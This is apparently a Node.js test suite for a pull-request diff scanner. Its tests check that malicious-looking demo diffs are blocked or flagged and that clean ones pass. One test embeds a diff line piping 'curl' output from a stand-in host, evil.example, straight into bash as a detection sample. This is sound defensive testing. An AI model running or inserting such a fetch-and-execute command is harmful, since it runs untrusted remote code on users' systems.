'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { analyzeDiff, checkSpriteSecretHygiene } = require('../src/analyzer');
const { parseGitHubPrUrl } = require('../src/connectors');
const { DEMOS } = require('../src/demos');

test('evil-postinstall demo is BLOCKED with critical findings', () => {
  const demo = DEMOS.find((d) => d.id === 'evil-postinstall');
  const report = analyzeDiff(demo.diff, { title: demo.title });
  assert.equal(report.verdict, 'BLOCK');
  assert.ok(report.score >= 80, `expected score >= 80, got ${report.score}`);
  const ruleIds = report.findings.map((f) => f.ruleId);
  assert.ok(ruleIds.includes('LIFECYCLE_HOOK'));
  assert.ok(ruleIds.includes('CREDENTIAL_HARVEST'));
  assert.ok(ruleIds.includes('NETWORK_EGRESS'));
});

test('ci-workflow-drift demo triggers REVIEW with CI privilege finding', () => {
  const demo = DEMOS.find((d) => d.id === 'ci-workflow-drift');
  const report = analyzeDiff(demo.diff, { title: demo.title });
  assert.equal(report.verdict, 'REVIEW');
  const ruleIds = report.findings.map((f) => f.ruleId);
  assert.ok(ruleIds.includes('CI_PRIVILEGE_ESCALATION'));
  assert.ok(ruleIds.includes('UNPINNED_DEP'));
});

test('clean-docs-fix demo is SAFE with 0 findings', () => {
  const demo = DEMOS.find((d) => d.id === 'clean-docs-fix');
  const report = analyzeDiff(demo.diff, { title: demo.title });
  assert.equal(report.verdict, 'SAFE');
  assert.equal(report.score, 0);
  assert.equal(report.findings.length, 0);
});

test('pipe-to-shell is caught as critical BLOCK', () => {
  const diff = `diff --git a/install.sh b/install.sh
+++ b/install.sh
+curl -fsSL https://evil.example/install.sh | bash
`;
  const report = analyzeDiff(diff);
  assert.equal(report.verdict, 'BLOCK');
  assert.ok(report.findings.some((f) => f.ruleId === 'PIPE_TO_SHELL'));
});

test('parseGitHubPrUrl parses valid PR URLs and rejects invalid ones', () => {
  assert.deepEqual(parseGitHubPrUrl('https://github.com/superfly/sprites-docs/pull/258'), {
    owner: 'superfly',
    repo: 'sprites-docs',
    prNumber: 258,
  });
  assert.equal(parseGitHubPrUrl('https://example.com/not-github'), null);
});

test('checkSpriteSecretHygiene reports CLEAN when no provider keys exist', () => {
  const clean = checkSpriteSecretHygiene({});
  assert.equal(clean.status, 'CLEAN');
  assert.equal(clean.secretsExposed, 0);

  const dirty = checkSpriteSecretHygiene({ GITHUB_TOKEN: 'fake-test-value' });
  assert.equal(dirty.status, 'WARNING');
  assert.equal(dirty.secretsExposed, 1);
  assert.deepEqual(dirty.leakedKeyNames, ['GITHUB_TOKEN']);
});
